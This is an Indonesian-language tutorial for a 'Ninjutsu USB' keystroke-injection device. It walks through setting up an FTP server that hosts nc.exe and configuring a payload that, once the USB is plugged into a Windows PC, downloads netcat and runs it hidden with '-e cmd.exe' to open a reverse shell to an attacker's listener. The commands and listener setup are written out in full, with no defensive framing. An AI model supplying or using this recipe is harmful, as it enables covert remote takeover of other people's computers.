Seperti yang sudah kita share di gitHub untuk menjalankan BackConnect pada windows kita menggunakan nc.exe yang sudah ada di FTP server kita
Alur dari payload netcat Ninjutsu USB adalah : Buka cmd.exe > Download nc.exe dari FTP server >  Jalankan nc.exe


Yang perlu di siapkan adalah :

* nc.exe (https://eternallybored.org/misc/netcat/)
* FTP Server
*  Ninjutsu USB tentunya


Langkah langkah :

1. Siapkan FTP Server (Bisa menggunakan Shared Hosting,dll)
2. Download nc.exe dari https://eternallybored.org/misc/netcat/ kemudian extract file zipnya, berisi banyak file seperti readme,source code,dll. Yang akan kita gunakan adalah file nc.exe
3. Upload file nc.exe tadi ke root direktori FTP Server
4. Gunakan payload [windows_netcat.ino](https://github.com/EthicNinja/Ninjutsu-USB/blob/master/libraries/NinjaKeyboard/examples/windows_netcat/windows_netcat.ino) 
5. Edit pada bagian host_ftp menjadi alamat FTP Server (domain/IP), port_ftp menjadi port FTP server
Contoh :  **en.winFTP("get","admin","admin123","serverftpku.com", "21","nc.exe");**
6. Edit pada bagian host_server menjadi IP Listener, port_server menjadi port Listener 
Contoh :  **en.winRUN("nc.exe 192.168.1.1 5555 -e cmd.exe -d");**
7. Upload payload ke Ninjutsu USB
8. Pada PC/Device Listener jalankan perintah nc -l -v -p 5555 (5555 adalah port yang sama yang di tulis pada payload port_server)
9. Tancapkan Ninjutsu USB ke PC yang akan di backconnect